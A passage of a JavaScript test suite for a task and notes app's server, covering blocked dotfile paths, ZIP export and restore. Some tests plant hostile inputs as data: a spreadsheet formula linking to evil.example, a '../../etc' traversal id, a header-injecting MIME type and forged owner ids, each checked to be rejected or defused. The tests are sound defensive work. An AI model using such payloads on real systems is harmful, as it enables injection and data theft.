      await expectNotFound(path);
    }
    // A dot or an @ is the same character however the request spells it.
    for (const path of ["/%2eenv", "/%2Egit/config", "/a/%2ehidden", "/%40fs/src/.env", "/%40vite/client"]) {
      await expectNotFound(path);
    }
    // Nor with a second slash in front, which used to turn ".env" into a host.
    for (const path of ["//.env", "//.git/config", "//@fs/src/.env", "/\\.env", "/.//.env"]) {
      await expectNotFound(path);
    }
    // Not even when such a file is really in the folder.
    const stray = await get("/.DS_Store");
    expect(stray.status).toBe(404);
    expect(stray.text).not.toContain("Finder");
  });

  it("still serves the page for any other path with no extension: that is what a route looks like", async () => {
    // Scanners ask for these too, but nothing tells them apart from a page
    // the app might have, so the server doesn't guess.
    for (const path of ["/console", "/graphql", "/actuator", "/debug/pprof", "/wp-admin", "/wp-json"]) {
      await expectThePage(path);
    }
    // A dot or an @ only counts at the start of a part (and an @ only in the first).
    for (const path of ["/v1.2/notes", "/a.b/c", "/people/@isaac", "/a@b", "/login?next=%2F.env"]) {
      await expectThePage(path);
    }
    // Broken percent-encoding is judged as written, not turned into an error.
    await expectThePage("/%zz");
    await expectThePage("/100%");
  });

  it("keeps /.well-known/ working exactly as before", async () => {
    // The sign-in documents for AI apps are answered before static files are
    // looked at, so the dot rule never sees them.
    const metadata = await get("/.well-known/oauth-authorization-server");
    expect({ status: metadata.status, type: metadata.type }).toEqual({ status: 200, type: JSON_TYPE });
    expect(JSON.parse(metadata.text).issuer).toBe("http://127.0.0.1:4173");
    const resource = await get("/.well-known/oauth-protected-resource");
    expect(resource.status).toBe(200);
    expect(JSON.parse(resource.text).resource).toBe("http://127.0.0.1:4173/api/mcp");

    // Anything else there was a plain 404 before there was a dot rule, and still is.
    await expectNotFound("/.well-known/openid-configuration");
    await expectNotFound("/.well-known/security.txt");
  });
});

describe("data export", () => {
  it("downloads everything a user has as a valid ZIP — and nothing of anyone else's, and no secrets", async () => {
    const owner = await login("exporter@example.com");
    const other = await login("someone-else@example.com");
    const headers = { Authorization: `Bearer ${owner}`, "Content-Type": "application/json" };
    const me = (await invoke("/api/apps/test-app/entities/User/me", { headers })).body;

    const post = async (entity, body, token = owner) =>
      (await invoke(`/api/apps/test-app/entities/${entity}`, {
        method: "POST",
        headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" },
        body,
      })).body;

    const trip = await post("Task", {
      title: 'Trip, "big" one',
      description: '=HYPERLINK("http://evil.example","click")',
      due_date: "2026-10-01",
      tags: ["travel", "family"],
    });
    await post("Task", { title: "Pack bags", parent_id: trip.id, due_date: "2026-09-30" });
    await post("Note", { title: "Plans/2026", content_text: "Line one\nLine two" });
    const day = newSchedule({ start: 7 * 60, end: 9 * 60 });
    day.slots[0].text = "Breakfast";
    await post("Note", { title: "Saturday", content_text: "Hidden while it's a schedule", schedule_json: JSON.stringify(day) });
    await post("DeletedNote", { note_id: "note_old", title: "Old idea", content_text: "gone" });
    await post("Task", { title: "Not yours", due_date: "2026-10-01" }, other);

    // A connected calendar, with credentials that must never leave the server.
    const now = new Date().toISOString();
    db.prepare(
      `INSERT INTO calendar_integrations (id, app_id, user_id, provider, external_account_id, external_account_email,
         access_token_enc, refresh_token_enc, scopes, status, is_default, created_date, updated_date)
       VALUES ('int_1', 'test-app', ?, 'google', 'sub-1', 'exporter@gmail.com', 'SECRET-ACCESS', 'SECRET-REFRESH', '', 'active', 1, ?, ?)`
    ).run(me.id, now, now);
    db.prepare(
      `INSERT INTO integration_calendars (id, app_id, integration_id, external_calendar_id, summary, item_kind, sync_enabled, created_date, updated_date)
       VALUES ('cal_1', 'test-app', 'int_1', 'primary', 'Work', 'task', 1, ?, ?)`
    ).run(now, now);

    // One attachment on disk, one whose file has gone missing.
    const rel = `test-app/${me.id}/${trip.id}/att_1_boarding.pdf`;
    const pdf = Buffer.from("%PDF-1.4 boarding pass");
    mkdirSync(join(tempDir, "attachments", "test-app", me.id, trip.id), { recursive: true });
    writeFileSync(join(tempDir, "attachments", rel), pdf);
    const insertAttachment = db.prepare(
      `INSERT INTO task_attachments (id, app_id, user_id, task_id, filename, mime_type, size_bytes, storage_path, is_image, created_date)
       VALUES (?, 'test-app', ?, ?, ?, 'application/pdf', ?, ?, 0, ?)`
    );
    insertAttachment.run("att_1", me.id, trip.id, "Boarding.PDF", pdf.length, rel, now);
    insertAttachment.run("att_2", me.id, trip.id, "lost.pdf", 10, `test-app/${me.id}/${trip.id}/att_2_lost.pdf`, now);

    const result = await invokeRaw("/api/apps/test-app/export", { headers: { Authorization: `Bearer ${owner}` } });
    expect(result.statusCode).toBe(200);
    expect(result.headers["Content-Type"]).toBe("application/zip");
    expect(Number(result.headers["Content-Length"])).toBe(result.body.length);
    const fileName = /filename="(zephyrly-export-\d{4}-\d{2}-\d{2})\.zip"/.exec(String(result.headers["Content-Disposition"]))?.[1];
    expect(fileName).toBeTruthy();

    const files = readZip(result.body);
    const at = (path) => files.get(`${fileName}/${path}`);
    expect(at("README.txt")?.toString()).toContain("Never included: passwords");

    const data = JSON.parse(at("data.json").toString());
    expect(data.format).toBe("zephyrly-export");
    expect(data.account.email).toBe("exporter@example.com");
    expect(data.tasks.map((t) => t.title).sort()).toEqual(["Pack bags", 'Trip, "big" one']);
    expect(data.notes.map((n) => n.title).sort()).toEqual(["Plans/2026", "Saturday"]);
    expect(data.recently_deleted.notes.map((n) => n.title)).toEqual(["Old idea"]);
    expect(data.priorities.length).toBeGreaterThan(0);
    expect(data.calendar_connections).toEqual([
      expect.objectContaining({
        provider: "google",
        account_email: "exporter@gmail.com",
        calendars: [expect.objectContaining({ name: "Work", holds: "tasks", synced: true })],
      }),
    ]);
    expect(data.attachments.find((a) => a.id === "att_2").file).toBeNull();

    // Nothing of the other account, and no credential anywhere in the archive.
    const everything = [...files.values()].map((b) => b.toString()).join("\n");
    expect(everything).not.toContain("Not yours");
    expect(everything).not.toContain("SECRET-ACCESS");
    expect(everything).not.toContain("SECRET-REFRESH");

    // The real file, under a folder named after its task (quotes stripped).
    expect(at("attachments/Trip, big one/Boarding.pdf")?.equals(pdf)).toBe(true);

    // Notes as Markdown, with a filename that can't escape its folder.
    expect(at("notes/Plans 2026.md")?.toString()).toBe("# Plans/2026\n\nLine one\nLine two\n");
    // A schedule note is its slots, then any text it keeps underneath.
    expect(at("notes/Saturday.md")?.toString()).toBe(
      "# Saturday\n\n- 7:00 AM – 8:00 AM: Breakfast\n- 8:00 AM – 9:00 AM\n\nHidden while it's a schedule\n"
    );

    // CSV: quoted properly, with the planted formula defused.
    const csv = at("tasks.csv").toString();
    expect(csv.startsWith("\ufeffTitle,Description")).toBe(true);
    expect(csv).toContain('"Trip, ""big"" one"');
    expect(csv).toContain(`"'=HYPERLINK(""http://evil.example"",""click"")"`);
    expect(csv).toContain("travel; family");
    expect(csv).toContain('Pack bags,,todo,2026-09-30');
  });

  it("requires sign-in", async () => {
    const result = await invokeRaw("/api/apps/test-app/export");
    expect(result.statusCode).toBe(401);
  });
});


describe("restore from an export", () => {
  const BOUNDARY = "----zephyrly-test-boundary";
  /** A multipart body carrying one file, as a browser would send it. */
  const multipart = (bytes, filename = "export.zip") =>
    Buffer.concat([
      Buffer.from(
        `--${BOUNDARY}\r\nContent-Disposition: form-data; name="file"; filename="${filename}"\r\nContent-Type: application/zip\r\n\r\n`
      ),
      bytes,
      Buffer.from(`\r\n--${BOUNDARY}--\r\n`),
    ]);
  const restore = (token, bytes, filename) =>
    invoke("/api/apps/test-app/restore", {
      method: "POST",
      headers: { Authorization: `Bearer ${token}`, "Content-Type": `multipart/form-data; boundary=${BOUNDARY}` },
      body: multipart(bytes, filename),
    });
  const api = (token) => async (method, path, body) =>
    (await invoke(`/api/apps/test-app${path}`, {
      method,
      headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" },
      body,
    })).body;
  const exportOf = async (token) => {
    const result = await invokeRaw("/api/apps/test-app/export", { headers: { Authorization: `Bearer ${token}` } });
    expect(result.statusCode).toBe(200);
    return result.body;
  };
  const dataJsonOf = (zip) => {
    const files = readZip(zip);
    const name = [...files.keys()].find((n) => n.endsWith("/data.json"));
    return JSON.parse(files.get(name).toString("utf8"));
  };
  const linkDoc = (taskId) =>
    JSON.stringify({
      type: "doc",
      content: [{ type: "paragraph", content: [{ type: "text", text: "Call the plumber", marks: [{ type: "taskLink", attrs: { taskId } }] }] }],
    });

  const expedition = JSON.stringify({ v: 1, by: "2026-11-01", started: "2026-09-01", reached: "" });
  const tripDay = JSON.stringify(changeEnd(newSchedule(), 7, 450).schedule);

  /** Account A: a bit of everything. */
  async function seedSource(email) {
    const a = await login(email);
    const as = api(a);
    const me = await as("GET", "/entities/User/me");
    const someday = await as("POST", "/entities/Priority", { name: "Someday", color: "purple", order: 9 });
    await as("POST", "/entities/SavedTag", { name: "home", expedition_json: expedition });
    const trip = await as("POST", "/entities/Task", {
      title: "Plan the trip", due_date: "2026-10-01", task_time: "9:00AM", task_end_time: "10:30AM",
      reminder: "before:60", priority_id: someday.id, tags: ["home"], status: "todo",
    });
    await as("POST", "/entities/Task", { title: "Book flights", parent_id: trip.id, due_date: "2026-09-30" });
    await as("POST", "/entities/Note", {
      title: "Trip notes", content_text: "Call the plumber", content_json: linkDoc(trip.id), priority_id: someday.id, schedule_json: tripDay,
    });
    await as("POST", "/entities/DeletedTask", { task_id: "task_gone", title: "Old errand", due_date: "2026-09-01" });
    await as("POST", "/entities/DeletedNote", { note_id: "note_gone", title: "Old idea", content_text: "gone" });
    // From a connected calendar: sync brings these back, so restore skips them.
    db.prepare(
      `INSERT INTO tasks (id, app_id, title, created_by_id, created_by, created_date, updated_date, source_provider, source_kind, due_date)
       VALUES (?, 'test-app', 'Dentist (Google)', ?, ?, ?, ?, 'google', 'event', '2026-10-02')`
    ).run(`task_cal_${me.id}`, me.id, me.email, new Date().toISOString(), new Date().toISOString());
    // A file on the trip.
    const boarding = Buffer.from("%PDF-1.4 boarding pass for the trip");
    const upload = await invoke(`/api/apps/test-app/tasks/${trip.id}/attachments`, {
      method: "POST",
      headers: { Authorization: `Bearer ${a}`, "Content-Type": `multipart/form-data; boundary=${BOUNDARY}` },
      body: Buffer.concat([
        Buffer.from(`--${BOUNDARY}\r\nContent-Disposition: form-data; name="file"; filename="Boarding.pdf"\r\nContent-Type: application/pdf\r\n\r\n`),
        boarding,
        Buffer.from(`\r\n--${BOUNDARY}--\r\n`),
      ]),
    });
    expect(upload.statusCode).toBe(201);
    return { a, me, trip, someday, boarding };
  }

  it("brings everything into another account, owned by that account, and a second restore adds nothing", async () => {
    const { a, me: meA, trip, boarding } = await seedSource("restore-source@example.com");
    const zip = await exportOf(a);

    const b = await login("restore-target@example.com");
    const bs = api(b);
    const meB = await bs("GET", "/entities/User/me");

    const first = await restore(b, zip);
    expect(first.statusCode).toBe(200);
    expect(first.body.added).toEqual({ tasks: 2, notes: 1, priorities: 1, tags: 1, recentlyDeleted: 2, files: 1 });
    expect(first.body.notes.join(" ")).toContain("1 item from connected calendars skipped");

    const tasks = await bs("GET", "/entities/Task");
    const restoredTrip = tasks.find((t) => t.title === "Plan the trip");
    const flights = tasks.find((t) => t.title === "Book flights");
    expect(tasks.map((t) => t.title).sort()).toEqual(["Book flights", "Plan the trip"]);
    // A's ids are taken, so B's copies get fresh ones — and still point at each other.
    expect(restoredTrip.id).not.toBe(trip.id);
    expect(flights.parent_id).toBe(restoredTrip.id);
    expect(restoredTrip).toMatchObject({ task_time: "9:00AM", task_end_time: "10:30AM", reminder: "before:60", tags: ["home"] });

    // Priority matched by name to B's own (created, since B had no "Someday").
    const priorities = await bs("GET", "/entities/Priority");
    const someday = priorities.find((p) => p.name === "Someday");
    expect(someday).toMatchObject({ color: "purple" });
    expect(restoredTrip.priority_id).toBe(someday.id);

    // The note's task link follows the task to its new id.
    const [note] = await bs("GET", "/entities/Note");
    expect(note.content_json).toContain(restoredTrip.id);
    expect(note.content_json).not.toContain(trip.id);
    expect(note.priority_id).toBe(someday.id);
    expect(note.schedule_json).toBe(tripDay);

    expect((await bs("GET", "/entities/DeletedTask")).map((t) => t.title)).toEqual(["Old errand"]);
    expect((await bs("GET", "/entities/DeletedNote")).map((n) => n.title)).toEqual(["Old idea"]);
    expect((await bs("GET", "/entities/SavedTag")).find((t) => t.name === "home")).toMatchObject({ expedition_json: expedition });

    // The file, byte for byte, on B's copy of the task and counted against B.
    const [attachment] = (await bs("GET", `/tasks/${restoredTrip.id}/attachments`)).attachments;
    expect(attachment).toMatchObject({ filename: "Boarding.pdf", mime_type: "application/pdf", size_bytes: boarding.length });
    const stored = db.prepare("SELECT storage_path FROM task_attachments WHERE id = ?").get(attachment.id).storage_path;
    expect(readFileSync(join(tempDir, "attachments", stored)).equals(boarding)).toBe(true);

    // Every restored row belongs to B; nothing of A's changed hands.
    for (const table of ["tasks", "notes", "priorities", "saved_tags", "deleted_tasks", "deleted_notes"]) {
      const owners = db.prepare(`SELECT DISTINCT created_by_id FROM ${table} WHERE created_by_id IN (?, ?)`).all(meA.id, meB.id);
      expect(owners.length).toBeGreaterThan(0);
    }
    expect(db.prepare(`SELECT COUNT(*) n FROM tasks WHERE created_by_id = ? AND title = 'Plan the trip'`).get(meA.id).n).toBe(1);
    expect(db.prepare(`SELECT user_id FROM task_attachments WHERE id = ?`).get(attachment.id).user_id).toBe(meB.id);

    // Again: already there, so nothing is added.
    const second = await restore(b, zip);
    expect(second.statusCode).toBe(200);
    expect(second.body.added).toEqual({ tasks: 0, notes: 0, priorities: 0, tags: 0, recentlyDeleted: 0, files: 0 });
    expect((await bs("GET", "/entities/Task")).length).toBe(2);
    expect((await bs(`GET`, `/tasks/${restoredTrip.id}/attachments`)).attachments).toHaveLength(1);

    // Restoring A's export into A adds nothing either.
    const own = await restore(a, zip);
    expect(own.body.added).toEqual({ tasks: 0, notes: 0, priorities: 0, tags: 0, recentlyDeleted: 0, files: 0 });
  });

  it("adds back only what's missing — a deleted task returns with its file, edits elsewhere are kept", async () => {
    const c = await login("restore-partial@example.com");
    const cs = api(c);
    const keep = await cs("POST", "/entities/Task", { title: "Keep me", due_date: "2026-10-01" });
    const lose = await cs("POST", "/entities/Task", { title: "Lose me", due_date: "2026-10-01" });
    const zip = await exportOf(c);

    await cs("PUT", `/entities/Task/${keep.id}`, { title: "Keep me (edited)" });
    // Deleted outright, not via Recently deleted.
    db.prepare("DELETE FROM tasks WHERE id = ?").run(lose.id);

    const result = await restore(c, zip);
    expect(result.body.added.tasks).toBe(1);
    const titles = (await cs("GET", "/entities/Task")).map((t) => t.title).sort();
    expect(titles).toEqual(["Keep me (edited)", "Lose me"]);
    // Its id was free again, so it comes back under the same one.
    expect((await cs("GET", `/entities/Task/${lose.id}`)).title).toBe("Lose me");
  });

  it("leaves a task that's in Recently deleted there", async () => {
    const d = await login("restore-trash@example.com");
    const ds = api(d);
    const task = await ds("POST", "/entities/Task", { title: "Binned", due_date: "2026-10-01" });
    const zip = await exportOf(d);
    await ds("POST", "/entities/DeletedTask", { task_id: task.id, title: "Binned" });
    await ds("DELETE", `/entities/Task/${task.id}`);

    const result = await restore(d, zip);
    expect(result.body.added.tasks).toBe(0);
    expect(result.body.notes.join(" ")).toContain("in Recently deleted");
  });

  it("contains a hostile file: owners, ids and oversized fields from the file don't get through", async () => {
    const victim = await login("restore-victim@example.com");
    const vs = api(victim);
    const meVictim = await vs("GET", "/entities/User/me");
    const theirs = await vs("POST", "/entities/Task", { title: "Victim's task", due_date: "2026-10-01" });

    const attacker = await login("restore-attacker@example.com");
    const as = api(attacker);
    const hostile = {
      format: "zephyrly-export",
      version: 1,
      tasks: [
        // Claims the victim as owner and reuses the victim's task id.
        { id: theirs.id, title: "Planted", due_date: "2026-10-01", created_by_id: meVictim.id, created_by: meVictim.email },
        { id: "../../etc", title: "Odd id", due_date: "2026-10-01" },
        { id: "task_huge", title: "x".repeat(5000), due_date: "2026-10-01" },
        { id: "task_objects", title: { not: "text" }, due_date: "2026-10-01" },
        { id: "task_orphan", title: "Orphan", parent_id: "task_nowhere" },
        "not a record",
      ],
      notes: [{ id: "note_x", title: "Hi", created_by_id: meVictim.id, content_json: "{not json" }],
      priorities: [{ id: "p1", name: "" }],
      attachments: [{ id: "att_x", task_id: theirs.id, filename: "evil.html", mime_type: "text/html\r\nX-Evil: 1", file: "attachments/x/evil.html" }],
    };
    const result = await restore(attacker, Buffer.from(JSON.stringify(hostile)), "data.json");
    expect(result.statusCode).toBe(200);
    expect(result.body.added).toMatchObject({ tasks: 2, notes: 1 });
    expect(result.body.notes.join(" ")).toMatch(/3 records couldn't be read/);
    expect(result.body.notes.join(" ")).toMatch(/1 subtask skipped/);

    // The victim's task is untouched and the victim gained nothing.
    expect((await vs("GET", `/entities/Task/${theirs.id}`)).title).toBe("Victim's task");
    expect((await vs("GET", "/entities/Task")).map((t) => t.title)).toEqual(["Victim's task"]);
    expect(await vs("GET", "/entities/Note")).toEqual([]);

    // The attacker's copies are the attacker's, under fresh, safe ids.
    const planted = (await as("GET", "/entities/Task")).map((t) => ({ id: t.id, title: t.title }));
    expect(planted.map((t) => t.title).sort()).toEqual(["Odd id", "Planted"]);
    for (const t of planted) expect(t.id).toMatch(/^task_[0-9a-f-]{36}$/);
    // The planted file names a task that isn't the attacker's, so it's skipped.
    expect(db.prepare("SELECT COUNT(*) n FROM task_attachments WHERE filename = 'evil.html'").get().n).toBe(0);
  });

  it("explains what it can't use", async () => {
    const e = await login("restore-errors@example.com");
    const bad = async (bytes, filename = "export.zip") => (await restore(e, bytes, filename)).body;

    expect((await bad(Buffer.from("PK\u0003\u0004 definitely not a real zip"))).code).toBe("restore_bad_zip");
    expect((await bad(Buffer.from(JSON.stringify({ tasks: [] })), "data.json")).code).toBe("restore_not_export");
    expect((await bad(Buffer.from("hello"), "notes.txt")).code).toBe("restore_not_export");
    expect((await bad(Buffer.from(JSON.stringify({ format: "zephyrly-export", version: 2 })), "data.json")).code).toBe(
      "restore_newer_version"
    );
    const noData = await writeZip([{ name: "export/README.txt", data: "hi" }]);
    expect((await bad(noData)).code).toBe("restore_not_export");

    const unsigned = await invoke("/api/apps/test-app/restore", { method: "POST", headers: {}, body: "" });
    expect(unsigned.statusCode).toBe(401);
  });

  it("restores records from a bare data.json and says the files need the .zip", async () => {
    const { a } = await seedSource("restore-source-json@example.com");
    const data = dataJsonOf(await exportOf(a));
    const f = await login("restore-json-only@example.com");
    const result = await restore(f, Buffer.from(JSON.stringify(data)), "data.json");
    expect(result.body.added).toMatchObject({ tasks: 2, files: 0 });
    expect(result.body.notes.join(" ")).toContain("only data.json was uploaded");
  });

  it("takes an export made before names were read as UTF-8: real names, and no doubled files", async () => {
    const realName = "Résumé 日本.pdf";
    const oldName = Buffer.from(realName, "utf8").toString("latin1");
    const g = await login("restore-old-names@example.com");
    const task = await api(g)("POST", "/entities/Task", { title: "Job hunt", due_date: "2026-10-01" });
    const upload = await invoke(`/api/apps/test-app/tasks/${task.id}/attachments`, {
      method: "POST",
      headers: { Authorization: `Bearer ${g}`, "Content-Type": `multipart/form-data; boundary=${BOUNDARY}` },
      body: Buffer.concat([
        Buffer.from(`--${BOUNDARY}\r\nContent-Disposition: form-data; name="file"; filename="${realName}"\r\nContent-Type: application/pdf\r\n\r\n`),
        Buffer.from("%PDF-1.4 résumé"),
        Buffer.from(`\r\n--${BOUNDARY}--\r\n`),
      ]),
    });
    // Stored the way the old upload parser left it, and exported that way.
    db.prepare("UPDATE task_attachments SET filename = ? WHERE id = ?").run(oldName, upload.body.id);
    const zip = await exportOf(g);
    expect(dataJsonOf(zip).attachments.map((a) => a.filename)).toEqual([oldName]);

    // The boot repair fixes the stored name; the old export still matches it.
    createDatabase(config).close();
    expect((await restore(g, zip)).body.added.files).toBe(0);
    expect((await api(g)("GET", `/tasks/${task.id}/attachments`)).attachments.map((a) => a.filename)).toEqual([realName]);

    // Into another account, the file arrives under its real name.
    const h = await login("restore-old-names-target@example.com");
    expect((await restore(h, zip)).body.added).toMatchObject({ tasks: 1, files: 1 });
    const [copy] = await api(h)("GET", "/entities/Task");
    expect((await api(h)("GET", `/tasks/${copy.id}/attachments`)).attachments.map((a) => a.filename)).toEqual([realName]);
  });

  /** Upload a PDF to a task, as a browser would. */
  const uploadPdf = async (token, taskId, filename, bytes) => {
    const result = await invoke(`/api/apps/test-app/tasks/${taskId}/attachments`, {
      method: "POST",
      headers: { Authorization: `Bearer ${token}`, "Content-Type": `multipart/form-data; boundary=${BOUNDARY}` },
      body: Buffer.concat([
        Buffer.from(`--${BOUNDARY}\r\nContent-Disposition: form-data; name="file"; filename="${filename}"\r\nContent-Type: application/pdf\r\n\r\n`),
        bytes,
        Buffer.from(`\r\n--${BOUNDARY}--\r\n`),
      ]),
    });
    expect(result.statusCode).toBe(201);
    return result.body;
  };

  it("a task back under its old id gets the files held for it — once, and as a live task's", async () => {
    const j = await login("restore-same-id@example.com");
    const js = api(j);
    const task = await js("POST", "/entities/Task", { title: "Taxes", due_date: "2026-10-01" });
    const w2 = Buffer.from("%PDF-1.4 W-2");
    const uploaded = await uploadPdf(j, task.id, "W-2.pdf", w2);
    const zip = await exportOf(j);
    // Deleted, and its Recently deleted record never arrived: the file is held.
    await js("DELETE", `/entities/Task/${task.id}`);
    const held = () => db.prepare("SELECT COUNT(*) n FROM task_attachments WHERE task_id = ? AND task_deleted_at IS NOT NULL").get(task.id).n;
    expect(held()).toBe(1);

    const result = await restore(j, zip);
    expect(result.body.added).toMatchObject({ tasks: 1, files: 0 });
    // Its id was free, so it's back under it — with the file it had, not a
    // second copy from the archive.
    expect((await js("GET", `/entities/Task/${task.id}`)).attachment_count).toBe(1);
    expect((await js("GET", `/tasks/${task.id}/attachments`)).attachments.map((a) => a.id)).toEqual([uploaded.id]);
    expect(held()).toBe(0);
    // A live task's file now, so the held-file timer leaves it be.
    await invoke("/api/health");
    const bytes = await invokeRaw(`/api/apps/test-app/attachments/${uploaded.id}`, { headers: { Authorization: `Bearer ${j}` } });
    expect(bytes.body.equals(w2)).toBe(true);
  });

  it("a task in Recently deleted comes across with its files, which come back when it's restored from there", async () => {
    const k = await login("restore-trash-files@example.com");
    const ks = api(k);
    const task = await ks("POST", "/entities/Task", { title: "Old receipts", due_date: "2026-10-01" });
    const receipt = Buffer.from("%PDF-1.4 receipt");
    await uploadPdf(k, task.id, "receipt.pdf", receipt);
    await ks("DELETE", `/entities/Task/${task.id}`);
    await ks("POST", "/entities/DeletedTask", { task_id: task.id, title: "Old receipts", due_date: "2026-10-01" });
    const zip = await exportOf(k);
    const inZip = [...readZip(zip).entries()].find(([name]) => name.endsWith("/attachments/Old receipts/receipt.pdf"));
    expect(inZip?.[1].equals(receipt)).toBe(true);

    const m = await login("restore-trash-files-target@example.com");
    const ms = api(m);
    expect((await restore(m, zip)).body.added).toMatchObject({ tasks: 0, recentlyDeleted: 1, files: 1 });
    // Held for the item in Recently deleted, and counted against this account.
    expect((await ms("GET", "/attachments/usage")).biggest_tasks).toEqual([
      expect.objectContaining({ task_title: "Old receipts", file_count: 1, total_bytes: receipt.length, in_recently_deleted: true }),
    ]);
    expect((await ms("GET", "/attachments?q=receipt")).attachments).toEqual([]);
    // Again: already there, file included.
    expect((await restore(m, zip)).body.added).toMatchObject({ recentlyDeleted: 0, files: 0 });

    // Restored from Recently deleted the way the app does it.
    const [record] = await ms("GET", "/entities/DeletedTask");
    const back = await ms("POST", "/entities/Task", { title: record.title, due_date: record.due_date, restores_task_id: record.task_id });
    await ms("DELETE", `/entities/DeletedTask/${record.id}`);
    const [file] = (await ms("GET", `/tasks/${back.id}/attachments`)).attachments;
    expect(file.filename).toBe("receipt.pdf");
    const bytes = await invokeRaw(`/api/apps/test-app/attachments/${file.id}`, { headers: { Authorization: `Bearer ${m}` } });
    expect(bytes.body.equals(receipt)).toBe(true);
    // The first account's copy is its own, still held in its Recently deleted.
    expect((await ks("GET", "/attachments/usage")).biggest_tasks).toEqual([
      expect.objectContaining({ task_title: "Old receipts", in_recently_deleted: true }),
    ]);
  });
});

describe("a deleted task's files", () => {
  const BOUNDARY = "----zephyrly-held-files-boundary";
  const DAY = 24 * 60 * 60 * 1000;
  const api = (token) => async (method, path, body) =>
    (await invoke(`/api/apps/test-app${path}`, {
      method,
      headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" },
      body,
    })).body;
  const upload = async (token, taskId, filename, text) => {
    const result = await invoke(`/api/apps/test-app/tasks/${taskId}/attachments`, {
      method: "POST",
      headers: { Authorization: `Bearer ${token}`, "Content-Type": `multipart/form-data; boundary=${BOUNDARY}` },
      body: Buffer.concat([
        Buffer.from(`--${BOUNDARY}\r\nContent-Disposition: form-data; name="file"; filename="${filename}"\r\nContent-Type: application/pdf\r\n\r\n`),
        Buffer.from(text),
        Buffer.from(`\r\n--${BOUNDARY}--\r\n`),
      ]),
    });
    expect(result.statusCode).toBe(201);
    return result.body;
  };
  /** Where a file's bytes are, read while its row still exists. */
  const pathOf = (attachmentId) =>
    join(tempDir, "attachments", db.prepare("SELECT storage_path FROM task_attachments WHERE id = ?").get(attachmentId).storage_path);
  const heldRows = (userId) =>
    db.prepare("SELECT id FROM task_attachments WHERE user_id = ? AND task_deleted_at IS NOT NULL").all(userId).map((r) => r.id);
  const filenames = async (as, taskId) => (await as("GET", `/tasks/${taskId}/attachments`)).attachments.map((a) => a.filename);
  const health = () => invoke("/api/health");

  /**
   * The app's delete (useOfflineMutation.deleteTasks): the task and each
   * subtask are deleted, and a snapshot goes to Recently deleted. Online the
   * requests race; offline the deletes replay first — as here.
   */
  const deleteLikeTheApp = async (as, task, subtasks = []) => {
    for (const subtask of subtasks) await as("DELETE", `/entities/Task/${subtask.id}`);
    await as("DELETE", `/entities/Task/${task.id}`);
    return as("POST", "/entities/DeletedTask", {
      task_id: task.id,
      title: task.title,
      due_date: task.due_date,
      subtasks: subtasks.map((s) => ({ id: s.id, title: s.title, status: "todo" })),
    });
  };
  /** The app's restore (RecentlyDeleted.handleRestore): new tasks naming the ones they bring back, then the record goes. */
  const restoreLikeTheApp = async (as, record) => {
    const task = await as("POST", "/entities/Task", { title: record.title, due_date: record.due_date, restores_task_id: record.task_id });
    const subtasks = [];
    for (const s of record.subtasks) {
      subtasks.push(await as("POST", "/entities/Task", { title: s.title, parent_id: task.id, restores_task_id: s.id }));
    }
    await as("DELETE", `/entities/DeletedTask/${record.id}`);
    return { task, subtasks };
  };

  it("keeps them in Recently deleted — on disk and counted, on no task — and a restore puts each back on its task", async () => {
    const token = await login("held-restore@example.com");
    const as = api(token);
    const me = await as("GET", "/entities/User/me");
    const trip = await as("POST", "/entities/Task", { title: "Plan the trip", due_date: "2026-10-01" });
    const flights = await as("POST", "/entities/Task", { title: "Book flights", parent_id: trip.id, due_date: "2026-10-01" });
    const pass = await upload(token, trip.id, "Boarding.pdf", "%PDF-1.4 boarding pass");
    const receipt = await upload(token, flights.id, "Receipt.pdf", "%PDF-1.4 the flight receipt, which is longer");
    const passPath = pathOf(pass.id);
    const receiptPath = pathOf(receipt.id);

    const record = await deleteLikeTheApp(as, trip, [flights]);

    // The bytes stay where they were, and still count against storage…
    expect(readFileSync(passPath, "utf8")).toBe("%PDF-1.4 boarding pass");
    expect(readFileSync(receiptPath, "utf8")).toBe("%PDF-1.4 the flight receipt, which is longer");
    const usage = await as("GET", "/attachments/usage");
    expect(usage.used_bytes).toBe(pass.size_bytes + receipt.size_bytes);
    // …as one line for the item in Recently deleted, the subtask's file included…
    expect(usage.biggest_tasks).toEqual([
      { task_id: trip.id, task_title: "Plan the trip", total_bytes: pass.size_bytes + receipt.size_bytes, file_count: 2, in_recently_deleted: true },
    ]);
    // …but they're on no task: none to list them on, and not in search.
    const listed = await invoke(`/api/apps/test-app/tasks/${trip.id}/attachments`, { headers: { Authorization: `Bearer ${token}` } });
    expect(listed.statusCode).toBe(404);
    expect((await as("GET", "/attachments?q=pdf")).attachments).toEqual([]);
    expect(heldRows(me.id).sort()).toEqual([pass.id, receipt.id].sort());

    const { task, subtasks: [sub] } = await restoreLikeTheApp(as, record);

    // A new task, carrying its file — the same file, byte for byte.
    expect(task.id).not.toBe(trip.id);
    expect(task.attachment_count).toBe(1);
    expect(await filenames(as, task.id)).toEqual(["Boarding.pdf"]);
    expect(await filenames(as, sub.id)).toEqual(["Receipt.pdf"]);
    const bytes = await invokeRaw(`/api/apps/test-app/attachments/${pass.id}`, { headers: { Authorization: `Bearer ${token}` } });
    expect(bytes.body.toString()).toBe("%PDF-1.4 boarding pass");
    const tasks = await as("GET", "/entities/Task");
    expect(tasks.find((t) => t.id === task.id).attachment_count).toBe(1);
    expect(tasks.find((t) => t.id === sub.id).attachment_count).toBe(1);

    // Nothing is held now, and deleting the record took nothing with it.
    expect(heldRows(me.id)).toEqual([]);
    expect(existsSync(passPath) && existsSync(receiptPath)).toBe(true);
    expect((await as("GET", "/attachments/usage")).biggest_tasks.map((l) => [l.task_title, l.file_count, l.in_recently_deleted])).toEqual([
      ["Book flights", 1, false],
      ["Plan the trip", 1, false],
    ]);
    expect((await as("GET", "/attachments?q=pdf")).attachments.map((a) => a.task_title).sort()).toEqual(["Book flights", "Plan the trip"]);
  });

  it("deleting it from Recently deleted removes its files for good — its own, and no one else's", async () => {
    const token = await login("held-permanent@example.com");
    const as = api(token);
    const oldPlan = await as("POST", "/entities/Task", { title: "Old plan", due_date: "2026-10-01" });
    const otherPlan = await as("POST", "/entities/Task", { title: "Other plan", due_date: "2026-10-01" });
    const live = await as("POST", "/entities/Task", { title: "Live plan", due_date: "2026-10-01" });
    const oldFile = await upload(token, oldPlan.id, "old.pdf", "old");
    const otherFile = await upload(token, otherPlan.id, "other.pdf", "other");
    const liveFile = await upload(token, live.id, "live.pdf", "live");
    const oldPath = pathOf(oldFile.id);
